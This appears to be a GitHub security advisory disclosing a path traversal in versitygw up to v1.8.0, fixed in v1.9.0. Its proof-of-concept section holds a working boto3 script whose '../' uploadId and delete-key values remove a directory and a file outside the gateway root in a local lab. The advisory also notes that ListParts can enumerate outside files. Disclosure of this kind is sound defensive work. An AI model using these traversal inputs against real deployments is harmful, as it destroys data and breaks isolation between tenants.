---
title: Path traversal via unvalidated uploadId and batch-delete keys
summary: Anyone who can write to one bucket can delete files and folders anywhere on the gateway's host, by putting ../ in a multipart upload ID or a batch delete key.
ghsa: GHSA-7qcr-88c3-f9p7
repo: versity/versitygw
severity: high
cwes: [CWE-22]
ecosystem: go
packages:
  - { name: github.com/versity/versitygw, affected: '<= v1.8.0', patched: v1.9.0 }
fixes:
  - https://github.com/versity/versitygw/pull/2457
credits:
  - { login: NotAFlightRisk, role: reporter }
  - { login: benmcclelland, role: coordinator }
  - { login: niksis02, role: remediation_developer }
  - { login: benmcclelland, role: remediation_reviewer }
timeline:
  - { date: 2026-09-28, event: reported }
  - { date: 2026-09-29, event: triaged }
  - { date: 2026-09-29, event: patched }
  - { date: 2026-10-13, event: released, note: v1.9.0 }
  - { date: 2026-10-13, event: published }
links:
  - { label: v1.9.0 release notes, url: 'https://github.com/versity/versitygw/releases/tag/v1.9.0' }
---

## Summary

An authenticated user with write access to a single bucket can delete files outside the gateway root on the POSIX/ScoutFS backend, by putting `../` in a multipart `uploadId` or in a `DeleteObjects` batch key.

This is because both values are passed straight to `filepath.Join` and then `os.RemoveAll`/`os.Remove`. This is the same path-traversal class as GHSA-4j3m, but a different code path: so that fix only reconciled the copy-source parsers, and these two inputs never pass the URL-path validator that rejects `..`.

## Proof of concept

Build the gateway at tag v1.8.0 (`go build -o versitygw ./cmd/versitygw`), create `lab/gwroot/mybucket` with a victim `lab/outside/lone_victim.txt` and `lab/outside/victimdir/` one level above the root, and run `versitygw --port 127.0.0.1:7070 posix lab/gwroot`. Then, as the configured principal:

```python
import boto3
from botocore.config import Config

s3 = boto3.client("s3", endpoint_url="http://127.0.0.1:7070",
                  aws_access_key_id="root", aws_secret_access_key="rootsecret",
                  config=Config(s3={"addressing_style": "path"}, signature_version="s3v4"))

# Multipart temp dir is mybucket/.sgwtmp/multipart/<hash>/, four levels below the
# root, so five '../' reach the root's parent and delete an outside directory tree.
s3.abort_multipart_upload(Bucket="mybucket", Key="x",
                          UploadId="../../../../../outside/victimdir")

# The batch-delete base is the bucket dir, so two '../' reach the sibling file.
s3.delete_objects(Bucket="mybucket",
                  Delete={"Objects": [{"Key": "../../outside/lone_victim.txt"}]})
```

Both `lab/outside/victimdir` and `lab/outside/lone_victim.txt` are gone afterwards. `AbortMultipartUpload` (`backend/posix/posix.go:3034`) recursively removes the traversed directory; `DeleteObject` (`:4587`) removes the single traversed file for each batch key. `ListParts` reads the traversed directory the same way, so it also enumerates outside files and returns their size and mtime.

## Impact

The backend `os.Chdir`s to the gateway root at startup, which sets the base for relative names but does not confine them, so `../` walks above it. Gateways commonly run as root because they `chown` created objects to map S3 identities, so the blast radius is the whole host filesystem. Authorization treats the key and uploadId as opaque strings and never sees the escape, so an ordinary tenant who owns one bucket can recursively delete and enumerate files outside any bucket. The maintainer rated the read-only copy-source sibling (GHSA-4j3m) high; this adds arbitrary deletion, a cross-tenant integrity and availability break.
